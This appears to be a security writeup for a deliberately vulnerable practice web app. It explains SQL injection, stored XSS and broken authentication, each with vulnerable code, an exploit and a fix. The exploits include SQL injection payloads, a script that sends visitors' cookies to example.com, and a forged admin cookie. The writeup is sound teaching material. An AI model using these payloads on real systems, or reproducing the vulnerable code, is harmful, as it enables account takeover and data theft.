# Security writeup

`vuln-lab` is a small shop/guestbook app with three intentional vulnerabilities, built
to practice finding and fixing real bug classes rather than just reading about them.
**Do not deploy this app anywhere public** — it is for local, offline learning only.

## 1. SQL Injection (CWE-89)

**Where:** `src/routes/auth.ts` (`POST /login`) and `src/routes/products.ts` (`GET /search`).

Both build SQL queries with string interpolation instead of parameters:

```ts
const query = `SELECT * FROM users WHERE username = '${username}' AND password = '${password}'`;
```

**Exploit — auth bypass:** log in with

- username: `admin' OR '1'='1' --`
- password: anything

The `--` comments out the password check, so the query becomes "match any row where username looks like that OR 1=1" — always true, logging in as the first user in the table.

**Exploit — data exfiltration via search:** on `/search`, enter

```
x' UNION SELECT username, password, 1 FROM users --
```

This appends the entire `users` table (including passwords) into the "product list" rendered on the page.

**Fix:** parameterized statements — the query and the data are sent separately, so input can never change the query's structure.

```ts
db.prepare("SELECT * FROM users WHERE username = ? AND password = ?").get(username, password);
```

This is exactly how the companion project, [`task-manager`](../task-manager), does it from the start.

## 2. Stored XSS (CWE-79)

**Where:** `src/routes/products.ts`, the comments section of `GET /products/:id`.

Comment text is inserted directly into the HTML response with no escaping:

```ts
const commentsHtml = comments.map((c) => `<li><b>${c.author}</b>: ${c.text}</li>`).join("");
```

**Exploit:** post a comment with text:

```html
<script>document.location = "https://example.com/steal?c=" + document.cookie</script>
```

Every visitor who views that product page now runs this script in their browser — in a real attack, exfiltrating their session cookie (made worse by vulnerability #3 below).

**Fix:** escape user-controlled content before interpolating it into HTML, or use a templating engine that auto-escapes by default (EJS, Pug, React, etc. all escape unless explicitly told not to). A minimal fix here:

```ts
function escapeHtml(s: string) {
  return s.replace(/[&<>"']/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c]!));
}
```

## 3. Broken Authentication (CWE-287 / CWE-384)

**Where:** `src/db/index.ts` (plaintext passwords) and `src/routes/auth.ts` (session cookie).

Two issues:

- Passwords are stored as plain text in the `users` table.
- "Login" just sets `res.cookie("user", user.username)` — a plain, unsigned, non-HttpOnly cookie. There is no server-side session at all.

**Exploit:** open devtools and run `document.cookie = "user=admin"` — you are now "logged in" as admin with zero credentials, from any page, including via the XSS in #2.

**Fix:**
- Hash passwords with `bcrypt` (or `argon2`) before storing, and compare hashes on login — never store or compare plaintext.
- Use real server-side sessions (e.g. `express-session` with a store) or signed, `HttpOnly`, `Secure` cookies that the server verifies on every request — never trust a cookie's raw value as identity.

## How this maps to the OWASP Top 10

| Vuln | OWASP category |
|---|---|
| SQL Injection | A03:2021 – Injection |
| Stored XSS | A03:2021 – Injection |
| Broken auth / session handling | A07:2021 – Identification and Authentication Failures |

For guided practice on these same bug classes with much more depth, see PortSwigger's [Web Security Academy](https://portswigger.net/web-security) — this project was built alongside it, not instead of it.
